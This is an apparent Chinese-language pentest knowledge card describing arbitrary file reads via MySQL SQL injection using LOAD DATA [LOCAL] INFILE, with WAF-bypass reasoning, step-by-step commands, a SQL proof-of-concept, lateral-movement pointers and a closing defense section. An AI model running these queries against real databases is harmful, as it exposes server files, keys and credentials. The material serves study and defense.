---
id: web-generic-sqli-mysql-load-data-infile-file-read
title: MySQL 文件读取另一条路：LOAD DATA [LOCAL] INFILE 把服务端/客户端文件导入临时表，BLOB + 随机终止符读二进制
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-load-data-infile-file-read
aliases:
- LOAD DATA INFILE 读文件
- LOAD DATA LOCAL INFILE
- MySQL 导入文件到临时表
- BLOB 读二进制文件
- FIELDS TERMINATED BY 随机串
- 替代 load_file
tags:
- sqli
- mysql
- file-read
- load-data
- local-infile
- blob
- arbitrary-file-read
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V737
  verified_at: '2026-11-14T06:45:32+08:00'
  notes: 已对照原文核对：LOAD DATA INFILE 随机 FIELDS/LINES 终止符整文件导入 BLOB/TEXT、服务端/客户端方向区分与 PoC 均与原文一致；卡内 HEX(tmp) 为二进制导出补充。与 union-load-file、rogue-server local-infile 系列 dedup related，非同链，理由成立。未执行 PoC。
---

## 一句话结论

当 `LOAD_FILE()` 被 WAF 拦截或函数不可用时，具备 `FILE` 权限的 MySQL 仍可用 `LOAD DATA INFILE '<path>' INTO TABLE <tmp>` 把服务端文件导入临时表再 `SELECT` 出来：用一个不可能出现在文件中的随机串作为 `FIELDS/LINES TERMINATED BY`，整个文件会作为一行一列落入字段；二进制文件用 `BLOB` 列接收，导出时 `HEX()` 还原。`LOAD DATA LOCAL INFILE` 则是读取客户端文件的变体（需客户端开启 local_infile）。

## 原理

- **LOAD DATA 的解析模型**：MySQL 按 `FIELDS TERMINATED BY`、`LINES TERMINATED BY` 等分隔符把输入文件切成行与列。若把分隔符设成一个长随机串（如 `xfdhgdhf`/`fydgtgtgt`），文件内容几乎不可能匹配，整份文件就作为一个字段值被插入表中。
- **为什么能读任意文件**：`LOAD DATA INFILE` 读取的是 MySQL 服务端主机上的文件，受 `FILE` 权限与 `@@secure_file_priv` 约束（非空时文件必须位于该目录）；与 `LOAD_FILE()` 的区别只是“读出后落到表里”，读取原语等价，但函数名不同，常能绕过只拦 `load_file` 的 WAF。
- **二进制处理的必要性**：文本列会做字符集转换，随意内容可能触发解析错误或截断；用 `BLOB` 列按字节接收，再 `HEX()` 输出即可无损带出任意二进制（配置文件、密钥、可执行文件等）。
- **LOCAL 变体的方向相反**：`LOAD DATA LOCAL INFILE` 读取的是**客户端**（发起连接的程序）上的文件，要求客户端允许 local_infile；在可控客户端/恶意服务端场景可用于读取连接方本地文件，不能读数据库服务器文件。

## 触发条件

- 可执行任意 SQL（注入点或已获得数据库账号），当前用户具备 `FILE` 权限；服务端读取还受 `@@secure_file_priv` 限制。
- 目标文件对 mysqld 进程可读，且大小小于 `max_allowed_packet`。
- 可创建临时表（通常具备 CREATE 权限）。
- `LOAD DATA LOCAL INFILE` 需要客户端启用 local_infile（连接串/驱动配置）。

## 利用步骤

1. 查询 `SELECT @@secure_file_priv, @@max_allowed_packet, @@version;`，确认可读范围与大小限制。
2. 建临时表：二进制用 `CREATE TABLE tmp_blob(tmp BLOB);`，文本用 `CREATE TABLE tmp_text(tmp TEXT);`。
3. 用随机终止符导入整文件：
   `LOAD DATA INFILE 'C:\\tools\\tmp\\1.txt' INTO TABLE tmp_blob FIELDS TERMINATED BY 'xfdhgdhf' LINES TERMINATED BY 'fydgtgtgt';`
4. 读取：`SELECT tmp FROM tmp_blob;`，二进制用 `SELECT HEX(tmp) FROM tmp_blob;` 或 `SELECT LENGTH(tmp);` 分段处理。
5. 客户端文件变体：`LOAD DATA LOCAL INFILE 'C:\\tools\\tmp\\1.txt' INTO TABLE tmp_blob ...`，需客户端 local_infile 开启。

## PoC

```sql
-- 服务端文本文件
CREATE TABLE tmp_text(tmp TEXT);
LOAD DATA INFILE 'C:\\tools\\tmp\\1.txt' INTO TABLE tmp_text FIELDS TERMINATED BY 'xfdhgdhf' LINES TERMINATED BY 'fydgtgtgt';
SELECT tmp FROM tmp_text;

-- 服务端二进制文件
CREATE TABLE tmp_blob(tmp BLOB);
LOAD DATA INFILE 'C:\\tools\\tmp\\1.txt' INTO TABLE tmp_blob FIELDS TERMINATED BY 'xfdhgdhf' LINES TERMINATED BY 'fydgtgtgt';
SELECT HEX(tmp) FROM tmp_blob;

-- 客户端文件（需客户端开启 local_infile）
LOAD DATA LOCAL INFILE 'C:\\tools\\tmp\\1.txt' INTO TABLE tmp_blob FIELDS TERMINATED BY 'xfdhgdhf' LINES TERMINATED BY 'fydgtgtgt';
```

## 变体与关联

- `LOAD_FILE()` 直读的 UNION 场景见 [[web-generic-sqli-mysql-union-load-file-read]]；本卡是函数被过滤时的替代读取通道。
- 恶意 MySQL 服务端诱导客户端 `LOAD DATA LOCAL INFILE` 读本地文件（反方向）见 [[defense-incident-response-mysql-rogue-server-local-infile-client-file-read]]。
- 读到的敏感文件可继续用于横向：数据库配置、SSH 私钥、Web 配置中的连接串等。
- 无 `FILE` 权限时可转向日志写文件/INTO OUTFILE 或注入本身的数据拖取。

## 检测与防御

- 业务账号撤销 `FILE` 权限；`secure_file_priv` 指向空/受限目录。
- 客户端/驱动禁用 `local_infile`（JDBC `allowLoadLocalInfile=false`、`local_infile=0`）。
- 监控 `LOAD DATA` 语句与临时表创建行为，尤其是随机长分隔符特征。
- 数据库审计与 WAF 同时覆盖 `LOAD_DATA`、`LOCAL INFILE` 关键字。
